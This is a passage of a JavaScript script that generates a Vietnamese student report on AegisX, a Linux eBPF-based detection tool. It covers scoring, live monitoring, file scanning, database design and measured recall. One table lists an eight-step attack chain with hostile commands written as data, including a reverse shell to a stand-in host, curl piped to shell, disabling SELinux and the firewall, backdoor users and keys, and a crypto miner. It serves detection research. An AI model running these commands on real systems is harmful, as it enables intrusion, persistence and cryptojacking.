main.push(P("Điểm đóng góp nằm trong [0, 100] và được quy về nhãn severity bởi hàm severity_for_score — một nguồn sự thật, nên điểm và nhãn không bao giờ lệch nhau. Chính sách tổ hợp lấy điểm lớn nhất theo từng chiều độc lập và cộng 10 nếu có chiều độc lập thứ hai (tối đa 100); lặp lại cùng một luật không làm điểm phồng lên."));
main.push(...figure(`${SVG}/h5_chamdiem.png`, 540, "Pipeline chấm điểm và quy về severity"));
main.push(...table(["Điểm", "Severity", "Ý nghĩa vận hành"], [
  ["0 – 9", "informational", "Không đóng góp đáng kể"],
  ["10 – 29", "low", "Ngữ cảnh, chưa đủ lập sự cố"],
  ["30 – 59", "medium", "Nên xem xét"],
  ["60 – 79", "high", "Ưu tiên điều tra"],
  ["80 – 100", "critical", "Khẩn cấp, lập sự cố (Incident)"],
], [16, 26, 58], "Dải điểm và nhãn severity tương ứng"));
main.push(H3("3.5.4. Chuỗi tấn công và thời điểm phát hiện"));
main.push(P("Một cuộc tấn công thật là một chuỗi nhiều bước; bắt được bất kỳ mắt xích sớm nào đều là cơ hội cắt chuỗi trước khi có thiệt hại. Bảng và hình dưới minh họa một vụ dropper đào tiền có cửa hậu: AegisX phát hiện ngay từ bước đầu, trong khi mục tiêu thật (đào tiền) mãi tới bước cuối mới xảy ra."));
main.push(...table(["Bước", "Hành động của kẻ tấn công", "AegisX phát hiện"], [
  ["0", "curl … | sh (tải payload)", "DOWNLOAD_PIPE_SHELL (75)"],
  ["1", "bash -i >& /dev/tcp/evil/4444", "BASH_SOCKET_SHELL (90) → Incident"],
  ["2", "unset HISTFILE", "SHELL_HISTORY_DISABLE (35)"],
  ["3", "setenforce 0 ; ufw disable", "SELINUX / FIREWALL (85/60)"],
  ["4", "echo KEY >> authorized_keys", "SSH_AUTHORIZED_KEYS_WRITE (85)"],
  ["5", "useradd -o -u 0 svc", "ROOT_USER_ADD (85)"],
  ["6", "chattr +i /tmp/.x/xmrig", "FILE_IMMUTABLE_SET (50)"],
  ["7", "xmrig -o stratum+tcp://… (MỤC TIÊU)", "STRATUM_MINER (60)"],
], [8, 54, 38], "Chuỗi tấn công 8 bước và thời điểm phát hiện"));
main.push(...figure(`${SVG}/h6_killchain.png`, 580, "Chuỗi tấn công (kill chain) và các điểm phát hiện"));
main.push(H2("3.6. Giám sát thời gian thực và phản hồi"));
main.push(H3("3.6.1. Giám sát thời gian thực (aegisx live)"));
main.push(P("Lệnh aegisx live đọc /proc liên tục, biến mỗi tiến trình mới thành một quan sát và chạy qua đúng engine, in cảnh báo ngay khi tiến trình xuất hiện. Nó không thực thi gì và không ghi vào cơ sở dữ liệu."));
main.push(...figure(`${SVG}/h7_live.png`, 330, "Lưu đồ hoạt động của aegisx live kèm tương quan"));
main.push(H3("3.6.2. Tương quan chuỗi tấn công"));
main.push(P("Engine gộp các phát hiện cùng một dòng dõi tiến trình (reverse shell sinh ra các lệnh né tránh, cắm rễ, leo quyền phía sau) trong một cửa sổ thời gian thành một sự cố, hiển thị chuỗi giai đoạn và điểm tổ hợp. Hệ thống chỉ nối các tiến trình bản thân đã bị phát hiện (quan hệ cha–con), không gộp qua tổ tiên vô hại như init, nên hoạt động không liên quan vẫn tách riêng."));
main.push(H3("3.6.3. Phản hồi bằng thông báo (notify)"));
main.push(P("Khi phát hiện hành vi nguy hiểm, hệ thống đẩy một thông báo hệ thống lên màn hình và ghi một dòng vào nhật ký cảnh báo, nhờ đó người dùng không cần mở công cụ gì vẫn được báo. Đây là phản hồi tư vấn: hệ thống không kill, không chặn, không đổi trạng thái máy. Việc tự động chặn được hoãn có chủ đích vì phụ thuộc vào độ chính xác — một cú chặn nhầm (giết tiến trình hợp lệ) thường tệ hơn một cảnh báo nhầm."));
main.push(H3("3.6.4. Tuần tự phát hiện reverse shell"));
main.push(P("Hình dưới mô tả tuần tự xử lý khi một reverse shell xuất hiện: eBPF báo danh tính tiến trình theo thời gian thực, ảnh chụp /proc cung cấp đối số đầy đủ, engine khớp luật và lập sự cố, cuối cùng cảnh báo tới người vận hành."));
main.push(...figure(`${SVG}/h9_tuantu.png`, 580, "Sơ đồ tuần tự phát hiện một reverse shell"));
main.push(H2("3.7. Quét tệp tĩnh (aegisx scan)"));
main.push(P("Lệnh aegisx scan soi một tệp đang nằm yên (ví dụ vừa tải về) mà không thực thi gì, trả lời câu hỏi “phát hiện sau khi chạy thì muộn” bằng cách phát hiện sớm hơn — ngay ở mức tệp. Nó kết hợp ba lớp, tất cả chỉ đọc byte: (1) chạy chính 28 luật lên nội dung tệp; (2) tín hiệu tĩnh (entropy phát hiện đóng gói, SHA-256, chuỗi khả nghi); (3) nội dung ẩn hoặc sai định dạng (tệp polyglot, script trong SVG/HTML, hành động /Launch trong PDF, macro VBA trong Office, Exec trong tệp .desktop) và lộ nội dung đọc được giấu trong tệp."));
main.push(...figure(`${SVG}/h8_scan.png`, 460, "Lưu đồ hoạt động của aegisx scan (ba lớp)"));
main.push(P("Một giới hạn trung thực: aegisx scan chỉ lộ được nội dung thật sự tồn tại dưới dạng byte (comment, metadata, dữ liệu nối thêm); nếu kẻ tấn công giấu payload bằng steganography LSB (rải bit trong điểm ảnh) thì không thể đọc nếu không giải mã — đó là lĩnh vực steganalysis riêng, ngoài phạm vi."));
main.push(H2("3.8. Thiết kế cơ sở dữ liệu"));
main.push(H3("3.8.1. Các thực thể và thuộc tính"));
main.push(P("Dữ liệu được lưu trên PostgreSQL theo mô hình quan hệ, quản lý bằng SQLAlchemy và Alembic. Năm thực thể chính là devices, events, detections, incidents và correlation_candidates. Các bảng dưới mô tả những trường quan trọng của từng thực thể."));
main.push(...table(["Trường", "Kiểu", "Ràng buộc", "Mô tả"], [
  ["id", "UUID", "PK", "Định danh thiết bị"],
  ["external_id", "String", "Unique", "Mã thiết bị bên ngoài"],
  ["name", "String", "Not Null", "Tên thiết bị"],
  ["os / os_version / kernel", "String", "Not Null", "Hệ điều hành, phiên bản, nhân"],
  ["architecture", "String", "Not Null", "Kiến trúc CPU"],
  ["token_digest", "String", "Unique", "Băm token xác thực"],
  ["is_active", "Boolean", "Default true", "Thiết bị còn hoạt động"],
  ["created_at / updated_at", "Timestamp", "", "Thời điểm tạo / cập nhật"],
], [30, 16, 18, 36], "Thực thể devices (thiết bị)"));
main.push(...table(["Trường", "Kiểu", "Ràng buộc", "Mô tả"], [
  ["id", "UUID", "PK", "Định danh sự kiện"],
  ["device_id", "UUID", "FK → devices", "Thiết bị phát sinh"],
  ["event_type", "String", "Index", "Loại sự kiện"],
  ["source", "String", "Not Null", "Nguồn (eBPF / snapshot)"],
  ["timestamp", "Timestamp", "Not Null", "Thời điểm sự kiện"],
  ["process_id / parent_process_id", "Integer", "Null", "PID và PID cha"],
  ["process_boot_id", "UUID", "Null", "Định danh phiên khởi động"],
  ["process_start_time_ns", "BigInt", "Null", "Thời điểm khởi tạo tiến trình"],
  ["executable", "String", "Null", "Đường dẫn chương trình"],
  ["data", "JSON", "Not Null", "Dữ liệu sự kiện (gồm argv)"],
], [32, 14, 20, 34], "Thực thể events (sự kiện telemetry)"));
main.push(...table(["Trường", "Kiểu", "Ràng buộc", "Mô tả"], [
  ["id", "UUID", "PK", "Định danh phát hiện"],
  ["device_id", "UUID", "FK → devices", "Thiết bị"],
  ["source_event_id", "UUID", "FK → events", "Sự kiện nguồn (bằng chứng)"],
  ["rule_id", "String", "Not Null", "Luật đã khớp"],
  ["severity", "String", "Not Null", "Nhãn severity"],
  ["score_contribution", "Integer", "≥ 0", "Điểm đóng góp"],
  ["reason", "String", "Not Null", "Lý do dễ đọc"],
  ["evidence_event_ids", "JSON", "Null", "Danh sách bằng chứng"],
], [30, 14, 20, 36], "Thực thể detections (phát hiện)"));
main.push(...table(["Trường", "Kiểu", "Ràng buộc", "Mô tả"], [
  ["id", "UUID", "PK", "Định danh sự cố"],
  ["incident_key", "String(64)", "Unique", "Khóa sự cố"],
  ["device_id", "UUID", "FK → devices", "Thiết bị"],
  ["status", "String", "OPEN / INVESTIGATING / RESOLVED", "Trạng thái"],
  ["disposition", "String", "UNDETERMINED / …", "Kết luận"],
  ["severity / risk_score", "String / Int", "0 – 100", "Mức độ và điểm rủi ro"],
  ["confidence", "String", "medium / high", "Độ tin cậy"],
  ["first/last_evidence_at", "Timestamp", "", "Khoảng bằng chứng"],
], [30, 16, 24, 30], "Thực thể incidents (sự cố)"));
main.push(...table(["Trường", "Kiểu", "Ràng buộc", "Mô tả"], [
  ["id", "UUID", "PK", "Định danh ứng viên"],
  ["correlation_key", "String(64)", "Unique", "Khóa tương quan"],
  ["device_id", "UUID", "FK → devices", "Thiết bị"],
  ["strategy_id", "String", "Not Null", "Chiến lược tương quan"],
  ["confidence", "String", "low / medium / high", "Độ tin cậy"],
  ["aggregate_score", "Integer", "Not Null", "Điểm tổ hợp"],
  ["start/end_timestamp", "Timestamp", "", "Cửa sổ thời gian"],
], [30, 16, 24, 30], "Thực thể correlation_candidates (ứng viên tương quan)"));
main.push(H3("3.8.2. Chuẩn hóa dữ liệu"));
main.push(P("Lược đồ tuân thủ các dạng chuẩn của mô hình quan hệ. Dạng chuẩn 1 (1NF): mọi trường đều nguyên tử, mỗi bảng có khóa chính (UUID); các dữ liệu bán cấu trúc (argv, danh sách bằng chứng) được lưu trong cột JSON chuyên dụng thay vì lặp cột. Dạng chuẩn 2 (2NF): mỗi bảng chỉ xoay quanh một thực thể, mọi thuộc tính phụ thuộc đầy đủ vào khóa chính (ví dụ các trường của một phát hiện phụ thuộc vào id của phát hiện đó). Dạng chuẩn 3 (3NF): loại bỏ phụ thuộc bắc cầu — quan hệ giữa các thực thể được biểu diễn bằng khóa ngoại (device_id, source_event_id) thay vì sao chép dữ liệu, tránh dư thừa và bất nhất."));
main.push(H3("3.8.3. Sơ đồ quan hệ thực thể"));
main.push(P("Hình dưới thể hiện quan hệ giữa các thực thể. Một thiết bị có nhiều sự kiện, phát hiện, sự cố và ứng viên tương quan; mỗi phát hiện tham chiếu đúng một sự kiện nguồn. Quan hệ nhiều–nhiều giữa sự cố với các phát hiện/sự kiện được biểu diễn qua các bảng kết hợp."));
main.push(...figure(`${SVG}/h10_erd.png`, 585, "Sơ đồ quan hệ thực thể của cơ sở dữ liệu"));
main.push(H2("3.9. Kết quả đo lường và sai số"));
main.push(P("Harness đo khởi chạy các tiến trình thật, vô hại, tự kết thúc, bắt qua đúng đường ảnh chụp /proc và engine, rồi phân loại kết quả so với một oracle độc lập với bộ phát hiện. Positive là các fixture reverse shell loopback gửi 0 byte; benign là các ca vô hại, trong đó có bốn ca sát ranh giới quyết định. Mỗi kịch bản chạy 100 lần."));
main.push(...table(["Kịch bản", "TP / FN", "Tỉ lệ", "Khoảng tin cậy 95%"], [
  ["revshell_bash (×100)", "92 / 8", "recall 0,920", "[0,850; 0,959]"],
  ["revshell_python (×100)", "94 / 6", "recall 0,940", "[0,875; 0,972]"],
  ["hist_disable 20 ms (×100)", "98 / 2", "recall 0,980", "[0,930; 0,994]"],
  ["7 kịch bản benign (×100)", "FP 0 / 700", "fp 0,000", "[0,000; 0,005]"],
  ["Tổng reverse shell", "186 / 14", "recall 0,930", "[0,886; 0,958]"],
], [34, 18, 20, 28], "Kết quả đo lường recall và tỉ lệ báo nhầm (N = 100/kịch bản)"));
main.push(...figure(`${SH}/shot_measure.png`, 560, "Kết quả chạy đo lường N = 100 trên thực tế"));
main.push(P("Đọc đúng con số: recall reverse shell đạt khoảng 93% (kèm khoảng tin cậy [88,6%; 95,8%]); tỉ lệ báo nhầm là 0 trên 700 ca âm — gồm cả bốn ca sát ranh giới — với chặn trên của khoảng tin cậy khoảng 0,5%. Có bỏ lỡ thật 14/200, được báo cáo trung thực chứ không làm tròn lên 100%. Ranh giới của phép đo: recall chỉ đo cho reverse shell; các luật còn lại được kiểm bằng kiểm thử tất định, chưa đo bằng capture thật vì điều đó đòi hỏi chạy lệnh nguy hiểm."));
main.push(H2("3.10. Giao diện dòng lệnh"));
main.push(P("AegisX vận hành qua giao diện dòng lệnh. Các ảnh dưới minh họa output thực tế: luồng phát hiện thời gian thực và chuỗi tấn công của aegisx live, và kết quả quét tệp của aegisx scan."));
main.push(...figure(`${SH}/shot_live.png`, 520, "Giao diện aegisx live — phát hiện theo thời gian thực"));
main.push(...figure(`${SH}/shot_sequence.png`, 585, "aegisx live — chuỗi tấn công được tương quan"));
main.push(...figure(`${SH}/shot_scan.png`, 585, "Giao diện aegisx scan — quét tệp dropper"));
main.push(H2("3.11. Kết luận chương"));
main.push(P("Chương 3 đã trình bày trọn vẹn phân tích, thiết kế và kết quả thực nghiệm của AegisX: kiến trúc hai đường bằng chứng, engine 28 luật với chấm điểm nhất quán, giám sát thời gian thực và phản hồi, tương quan chuỗi tấn công, quét tệp tĩnh, cơ sở dữ liệu quan hệ chuẩn hóa và kết quả đo lường có khoảng tin cậy. Đây là cơ sở để Chương 4 tổng kết."));

/* ===== CHƯƠNG 4 ===== */
main.push(chap(4, "CHƯƠNG 4: KẾT LUẬN"));
main.push(H2("4.1. Kết quả đạt được"));
main.push(H3("4.1.1. Về mặt lý thuyết"));
main.push(P("Qua đề tài, em đã nắm được các kiến thức nền tảng về mã độc Linux, cơ chế telemetry nhân bằng eBPF và ảnh chụp /proc, mô hình phát hiện theo hành vi, khung MITRE ATT&CK, nguyên tắc chấm điểm–severity, thiết kế cơ sở dữ liệu quan hệ chuẩn hóa và nền tảng thống kê để đánh giá một bộ phân loại kèm khoảng tin cậy."));
main.push(H3("4.1.2. Về mặt thực nghiệm"));
main.push(P("Em đã xây dựng hoàn chỉnh AegisX với 28 luật phát hiện, chấm điểm nhất quán, giám sát thời gian thực, phản hồi bằng thông báo, tương quan chuỗi tấn công và quét tệp tĩnh — toàn bộ được kiểm chứng bằng hơn một nghìn ca kiểm thử tự động. Số đo cho thấy recall reverse shell khoảng 93% và tỉ lệ báo nhầm khoảng 0% trên các kịch bản đã chọn, kèm khoảng tin cậy rõ ràng."));
main.push(H2("4.2. Hạn chế còn tồn đọng"));
main.push(P("Một hệ an ninh đáng tin là hệ biết rõ ranh giới của mình. Các hạn chế được nêu trung thực dưới đây."));
main.push(...table(["Hạn chế", "Trạng thái"], [
  ["Chưa chạy mẫu mã độc thật — đo trên fixture an toàn", "Đã có quy trình VM cách ly; chưa đo thực nghiệm"],
  ["Chưa phủ ransomware mã hóa tệp ở mức thời gian chạy", "Quét tệp đã phủ tệp độc; file-I/O runtime chưa"],
  ["Luật tất định có thể bị né bởi biến thể cú pháp", "Đã cứng hóa dạng né FD; biến thể khác còn mở"],
  ["Steganography LSB giấu payload trong điểm ảnh", "Không đọc được nếu không giải mã (steganalysis riêng)"],
  ["Mới thử nghiệm trên một máy, một kernel", "Chưa tổng quát cho distro/kernel khác"],
  ["Kẻ tấn công có quyền root có thể tắt agent", "Không chống được; có luật phát hiện hành vi tắt giám sát"],
  ["Tỉ lệ báo nhầm đo trên 700 ca, chưa phải tải sản xuất", "Giới hạn đã biết"],
], [52, 48], "Các hạn chế còn tồn đọng của hệ thống"));
main.push(H2("4.3. Hướng phát triển trong tương lai"));
main.push(P("Trong tương lai, hệ thống có thể được phát triển theo các hướng: chạy mẫu mã độc thật trong máy ảo cách ly để đo recall sát thực tế; bổ sung cảm biến file-I/O để phát hiện ransomware mã hóa tệp; đối chiếu thực nghiệm với Falco/auditd; đo trên nhiều distro và kernel khác nhau; và nghiên cứu cơ chế chặn đảo-ngược-được (đóng băng tiến trình có người xác nhận) khi độ chính xác cho phép."));

/* ===== TÀI LIỆU THAM KHẢO ===== */
tocEntries.push({ level: 1, text: "TÀI LIỆU THAM KHẢO" });
targets.push({ kind: "toc", label: "TÀI LIỆU THAM KHẢO", text: "TÀI LIỆU THAM KHẢO" });
main.push(new Paragraph({ heading: HeadingLevel.HEADING_1, children: [new TextRun({ text: "TÀI LIỆU THAM KHẢO" })] }));
const refs = [
  "The MITRE Corporation, MITRE ATT&CK — Enterprise Matrix (Linux), https://attack.mitre.org, 2024.",
  "Brendan Gregg, BPF Performance Tools: Linux System and Application Observability, Addison-Wesley, 2019.",
  "Liz Rice, Learning eBPF, O'Reilly Media, 2023.",
  "The Linux Kernel Community, proc(5) — process information pseudo-filesystem, Linux man-pages, 2023.",
  "The Falco Project, Falco Documentation, https://falco.org/docs, 2024.",
  "The Linux Audit Project, auditd — Linux Audit Daemon, https://github.com/linux-audit, 2023.",
  "E. B. Wilson, Probable Inference, the Law of Succession, and Statistical Inference, Journal of the American Statistical Association, 1927.",
  "Sebastián Ramírez, FastAPI Documentation, https://fastapi.tiangolo.com, 2024.",
  "The PostgreSQL Global Development Group, PostgreSQL 16 Documentation, https://www.postgresql.org/docs, 2024.",
];
refs.forEach((r, i) => main.push(new Paragraph({ spacing: { after: 100, line: 340 },
  alignment: AlignmentType.JUSTIFIED, indent: { left: 420, hanging: 420 },
  children: [new TextRun({ text: `[${i + 1}]. ${r}`, size: 26 })] })));


/* ========================================================= FRONT MATTER ===== */
front.push(CTR("LỜI CẢM ƠN"));
front.push(P("Để hoàn thành được đồ án môn học PROJECT_1 này, trước hết em xin gửi lời cảm ơn chân thành đến quý Thầy Cô giảng viên Bộ môn Công nghệ Thông tin, Trường Đại học Giao thông Vận tải – Phân hiệu tại TP. Hồ Chí Minh. Những kiến thức nền tảng mà các Thầy Cô truyền đạt chính là bệ phóng để em đủ tự tin thực hiện một đề tài an ninh hệ thống có độ khó cao."));
front.push(P("Đặc biệt, em xin gửi lời cảm ơn sâu sắc đến ThS. Trần Phong Nhã và ThS. Phạm Quốc Khánh. Quá trình xây dựng AegisX không hề dễ dàng, nhất là ở các bài toán về telemetry nhân Linux (eBPF), thiết kế luật phát hiện tất định và đo lường sai số một cách trung thực. Những định hướng và góp ý thực tế từ các Thầy đã giúp em gỡ rối rất nhiều về mặt kiến trúc và phương pháp đánh giá."));
front.push(P("Do thực hiện độc lập trong thời gian của một học kỳ, đồ án chắc chắn còn thiếu sót. Em rất mong nhận được những nhận xét, góp ý của quý Thầy Cô để tiếp tục hoàn thiện sản phẩm. Em xin chân thành cảm ơn."));
front.push(CTR("NHẬN XÉT CỦA GIẢNG VIÊN HƯỚNG DẪN", { brk: true }));
for (let i = 0; i < 15; i++) front.push(new Paragraph({ spacing: { after: 170 },
  border: { bottom: { style: BorderStyle.DOTTED, size: 6, color: "9AA3AD", space: 2 } }, children: [] }));
front.push(new Paragraph({ alignment: AlignmentType.CENTER, spacing: { before: 200, after: 16 },
  children: [new TextRun({ text: "Tp. Hồ Chí Minh, ngày … tháng … năm 2026", size: 24 })] }));
front.push(new Paragraph({ alignment: AlignmentType.CENTER,
  children: [new TextRun({ text: "Giảng viên hướng dẫn", bold: true, size: 24 })] }));
// Mục lục (static, two-pass)
front.push(CTR("MỤC LỤC", { brk: true }));
for (const e of tocEntries) front.push(leader(e.text, PAGES[`toc:${e.text}`] || "",
  e.level === 1 ? 0 : (e.level === 2 ? 300 : 620), e.level === 1));
front.push(CTR("DANH MỤC SƠ ĐỒ, HÌNH ẢNH", { brk: true }));
for (const e of figEntries) front.push(leader(`${e.label}: ${e.text}`, PAGES[`fig:${e.label}`] || ""));
front.push(CTR("DANH MỤC BẢNG BIỂU", { brk: true }));
for (const e of tblEntries) front.push(leader(`${e.label}: ${e.text}`, PAGES[`tbl:${e.label}`] || ""));
front.push(CTR("DANH MỤC VIẾT TẮT", { brk: true }));
front.push(table(["Viết tắt", "Diễn giải"], [
  ["EDR", "Endpoint Detection and Response (phát hiện & phản hồi điểm cuối)"],
  ["eBPF", "extended Berkeley Packet Filter"],
  ["/proc", "Hệ thống tệp ảo mô tả tiến trình trong Linux"],
  ["argv", "Argument vector — vector đối số dòng lệnh"],
  ["PID / TGID", "Process ID / Thread Group ID"],
  ["C2", "Command and Control (máy chủ điều khiển)"],
  ["ATT&CK", "Adversarial Tactics, Techniques and Common Knowledge (MITRE)"],
  ["TP / FN / FP / TN", "True/False Positive, True/False Negative"],
  ["CI", "Confidence Interval (khoảng tin cậy)"],
  ["API", "Application Programming Interface"],
  ["CLI", "Command-Line Interface (giao diện dòng lệnh)"],
  ["CSDL", "Cơ sở dữ liệu"],
  ["ORM", "Object–Relational Mapping"],
  ["ELF", "Executable and Linkable Format"],
  ["VBA", "Visual Basic for Applications (macro trong Office)"],
  ["LSB", "Least Significant Bit (giấu tin trong bit thấp)"],
  ["SELinux", "Security-Enhanced Linux"],
  ["SSH", "Secure Shell"],
  ["UUID", "Universally Unique Identifier"],
  ["JSON", "JavaScript Object Notation"],
], [26, 74], null));
front.push(CTR("BẢNG PHÂN CÔNG CÔNG VIỆC", { brk: true }));
front.push(table(["STT", "Họ và tên", "MSSV", "Nội dung công việc", "Đóng góp"],
  [["1", "Nguyễn Lộc", "6451071043",
    "Toàn bộ đồ án: phân tích, thiết kế kiến trúc, lập trình engine và CLI, viết luật phát hiện, xây dựng đo lường và kiểm thử, soạn thảo báo cáo.", "100%"]],
  [8, 20, 18, 44, 10], null));

/* ========================================================= BUILD ============ */
fs.writeFileSync(`${DIR}/targets.json`, JSON.stringify(targets, null, 1));
const footer = () => new Footer({ children: [new Paragraph({ alignment: AlignmentType.CENTER,
  children: [new TextRun({ children: [PageNumber.CURRENT], size: 24 })] })] });
const pageProps = (fmt, start) => ({ page: { margin: { top: 1134, bottom: 1134, left: 1701, right: 1134 },
  pageNumbers: { start, formatType: fmt } } });
const doc = new Document({
  creator: "Nguyễn Lộc", title: "Báo cáo AegisX",
  styles: { default: { document: { run: { font: "Times New Roman", size: 26, color: "1A1A1A" } } },
    paragraphStyles: [
      { id: "Caption", name: "Caption", basedOn: "Normal", next: "Normal",
        run: { font: "Times New Roman", size: 24, italics: true } },
      { id: "Heading1", name: "Heading 1", basedOn: "Normal", next: "Normal", quickFormat: true,
        run: { font: "Times New Roman", size: 30, bold: true },
        paragraph: { alignment: AlignmentType.CENTER, spacing: { before: 120, after: 220, line: 300 }, keepNext: true, outlineLevel: 0, pageBreakBefore: true } },
      { id: "Heading2", name: "Heading 2", basedOn: "Normal", next: "Normal", quickFormat: true,
        run: { font: "Times New Roman", size: 27, bold: true },
        paragraph: { spacing: { before: 260, after: 120, line: 320 }, keepNext: true, outlineLevel: 1 } },
      { id: "Heading3", name: "Heading 3", basedOn: "Normal", next: "Normal", quickFormat: true,
        run: { font: "Times New Roman", size: 26, bold: true, italics: true },
        paragraph: { spacing: { before: 200, after: 100, line: 320 }, keepNext: true, outlineLevel: 2 } },
    ] },
  sections: [
    { properties: { page: { margin: { top: 1134, bottom: 1134, left: 1701, right: 1134 } } }, children: cover },
    { properties: pageProps(NumberFormat.LOWER_ROMAN, 1), footers: { default: footer() }, children: front },
    { properties: pageProps(NumberFormat.DECIMAL, 1), footers: { default: footer() }, children: main },
  ],
});
Packer.toBuffer(doc).then((buf) => { fs.writeFileSync(OUT, buf); console.log("wrote", OUT, buf.length, "| pages.json:", Object.keys(PAGES).length); });
